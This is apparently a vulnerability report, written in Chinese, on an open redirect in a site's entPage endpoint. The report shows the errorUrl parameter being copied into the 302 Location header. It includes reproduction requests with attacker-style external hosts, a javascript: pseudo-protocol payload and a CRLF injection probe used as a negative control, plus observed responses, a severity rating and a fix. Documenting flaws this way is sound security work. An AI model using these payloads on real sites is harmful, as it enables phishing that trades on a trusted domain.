# entPage errorUrl 未做任何白名单校验 → 302 Location 完全由 query 参数决定（开放跳转）

## 一、结论一句话

`GET /th/entPage` 的 `errorUrl` 参数值被逐字拼进 302 响应的 `Location` 头：换成外部域后 scheme+host+path 整段变成验证者域；填 `JaVaScRiPt:alert(document.domain)` 原样（含大小写混合）回显；带 `#fragment` 的值原样保留且 `?Message=` 被追加在 `#` 之后。服务端对跳转目标**零白名单、零同源比较、零协议限制**。

## 二、前置条件

1. 匿名只读 GET，无需账号 / 会话 / Cookie / Authorization。
2. 信道必须能到达应用层：本例 Tor SOCKS5（`socks5h 127.0.0.1:19071`，出口 216.239.90.19，与响应 `X-Request-Ip` 一致）。直连或其它出口若落 301→另一品牌域属地域伪影，需换出口重试。
3. `langId` 必须是数字（如 `1`）；写 `th` 会走 `tp[2003] Language Id: th has not found` 分支（`Location: ?Message=tp%5B%242003%5D...`）。
4. 每条请求带唯一 `cb=`，串行 ≥3.2s，便于把响应与请求一一对应。

## 三、复现步骤（每步只改一个变量）

公共 query（`$Q`，除 errorUrl 外全为官方值）：

```
langId=1&homeUrl=https%3A%2F%2F<brand-host>&signupUrl=https%3A%2F%2F<brand-host>%2Fth%2Fjoin&LoginUrl=https%3A%2F%2F<brand-host>%2Fth%2Flogin&CashierUrl=https%3A%2F%2F<brand-host>%2Fth%2Fdeposit&tpId=5
```

请求头固定：`Host: <brand-host>`、浏览器 UA、`x-site-id: 101`。

### 步骤 1 · 基线（证明该分支确实用 errorUrl 生成 302 目标）

```
GET /th/entPage?$Q&errorUrl=https%3A%2F%2F<brand-host>%2Fth%2Ferror&cb=qa1 HTTP/1.1
```

实测：

```
HTTP/1.1 302 Found
Server: PWS/8.3.1.0.8
Location: https://<brand-host>/th/error?Message=tp%5B%249000%5D%3A%2Ctid%3A...
```

### 步骤 2 · 唯一变量换成外部域（开放跳转成立）

```
GET /th/entPage?$Q&errorUrl=https%3A%2F%2Fqa-err.example%2Fth%2Ferror&cb=qa2 HTTP/1.1
```

实测：

```
HTTP/1.1 302 Found
Server: Byte-nginx
Location: https://qa-err.example/th/error?Message=tp%5B%249000%5D%3A%2Ctid%3A78a93374fe8c834fa0678b0d1d1270fb
```

⇒ 目标 scheme+host+path 全部来自我方输入并被逐字采用，无域白名单、无同源比较。
（`Server` 头在基线/测试两条里可能不同，属边缘 POP 差异，不是判别量；判别量只有「Location 是否整段跟随 errorUrl」。）

### 步骤 3 · 伪协议不被过滤

```
GET /th/entPage?$Q&errorUrl=JaVaScRiPt%3Aalert(document.domain)&cb=qa3 HTTP/1.1
```

实测：

```
HTTP/1.1 302 Found
Location: JaVaScRiPt:alert(document.domain)?Message=tp%5B%241000%5D%3A%2Ctid%3Ab7c1489989b6d35b28d9388132bcb81f
```

大小写混合原样保留 ⇒ 未做任何 scheme 归一化或拒绝。

### 步骤 4 · path 与 fragment 全保留

```
GET /th/entPage?$Q&errorUrl=https%3A%2F%2Fpoc.example%2Fph%23landing&cb=qa4 HTTP/1.1
```

实测：

```
HTTP/1.1 302 Found
Location: https://poc.example/ph#landing?Message=tp%5B%241000%5D%3A%2Ctid%3Ad802dda271f99b1717d41cf4e8091cf4
```

值未经任何规范化/剥离，`?Message=` 直接追加到 `#` 之后（浏览器侧会把它当成 fragment 的一部分，不影响外跳落点）。

### 步骤 5 · 阴性对照（明确排除 response splitting，不要误升 critical）

```
GET /th/entPage?$Q&errorUrl=https%3A%2F%2Fcrlf.example%0d%0aX-Probe%3A%20yes&cb=qa5 HTTP/1.1
```

实测：

```
HTTP/1.1 302 Found
Content-Type: application/json
Transfer-Encoding: chunked
（无 Location 头）
{"traceId":"1f588d5e791a3abe4acbf8fd88393bca","errorCodePrefix":"me","errorCode":9000,"message":"System error...","args":null}
```

另一形态（CRLF 落在 Location 的 path 段）→ `Location: https://<brand-host>/th/error%0d%0aX-Probe: 1?Message=...`（CRLF 被百分号编码，未产生新响应头）。
⇒ response splitting / header injection 不成立，本条的缺陷仅是「跳转目标不受约束」。

## 四、判据速查

| 现象 | 结论 |
|---|---|
| 换外部域后 Location 整段变成该域 | 域白名单缺失（开放跳转成立） |
| `javascript:`/`JaVaScRiPt:` 原样进 Location | 协议层过滤缺失（可升级面，未测浏览器消费侧） |
| `#fragment` 原样保留、`?Message=` 追加在 `#` 后 | 无规范化/剥离 |
| 含 CRLF 的值 → 无 Location + 9000 JSON | 不构成 response splitting，按开放跳转定级 |
| 所有形态 Location 都指回本站 | 该实例确有跳转白名单，本条不成立 |

## 五、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 301 到另一品牌域 / 404 页面 | 出口地域不对（CDN 地域分流伪影），换出口（本例 Tor 换节点）重试 |
| `Location: ?Message=tp%5B%242003%5D%3A...Language Id: th has not found` | `langId` 写成了非数字（如 `th`），改 `langId=1` |
| `Location: <本站>/th/error?Message=tp%5B%249000%5D...` | `tpId` 取值落到业务层系统错误分支（`tpId=5` 实测可复现），换 `tpId`/补全其它参数 |
| 走 mitm/录制型代理后 Location 被改写 | 必须 `curl -sk --noproxy '*'` 或裸 TCP/SOCKS 直连，否则全阴性假结论 |
| 想让浏览器真的执行 `javascript:` | 现代浏览器不会执行 302 的 `Location: javascript:`；如需证明脚本执行面，须找站内以该 Location 为跳转源消费的 WebView/旧内核，单独取证后再升级定级 |

## 六、影响与定级

1. 缺陷本体：面向用户的 302 跳转目标由 query 参数决定，服务端不做 scheme/主机白名单校验，也不限制为本站相对路径。
2. 实际危害：可构造 `<真实主站域名>/th/entPage?langId=1&...&errorUrl=https://<验证者域>/...` 的受信任域链接做钓鱼/凭据诱导首跳（受害者地址栏看到的是真实主站域名）。
3. 定 medium 未定 high：现代浏览器不执行 `Location: javascript:`，也未取得「受害者被接管」的闭环；但缺陷本体可确定性复现（多形态一致），不按 low 处理。
4. 与其它同目标条目的边界（不得合并）：X-Forwarded-Host `m.` 前缀触发的 307 是另一处（边缘/中间件 Host 归一化），机理与落点均不同；本条是 query 参数驱动 Location。

## 七、修复建议

跳转目标统一走显式白名单（只允许本站 relative path 或配置内的域名表），拒绝 `javascript:`/`data:`/`file:` 等非 http(s) 方案；`errorUrl` 这类回跳地址应由服务端会话或签名参数携带，不由 query 明文决定；同时对输出做 URL 规范化并拒绝 CRLF。

## 八、证伪条件（均已实测）

- 若改 errorUrl 为外部域后 Location 仍回本站 ⇒ 有白名单（实测整段变 qa-err.example）。
- 若 `javascript:` 形态被拒/被改写为 http ⇒ 有协议过滤（实测逐字回显）。
- 若含 `#fragment` 的值在 Location 中被截断或重排 ⇒ 做了规范化（实测原样保留）。
- 若含 CRLF 的 errorUrl 也在 Location 中产生新头 ⇒ 那是 response splitting，应按更高危定级（实测无 Location、转 9000 JSON）。

## 九、检索词

entPage、errorUrl、open redirect、开放重定向、302、Location、参数未校验、白名单缺失、javascript 伪协议、fragment 保留、Membersite、Next.js、钓鱼首跳、response splitting 阴性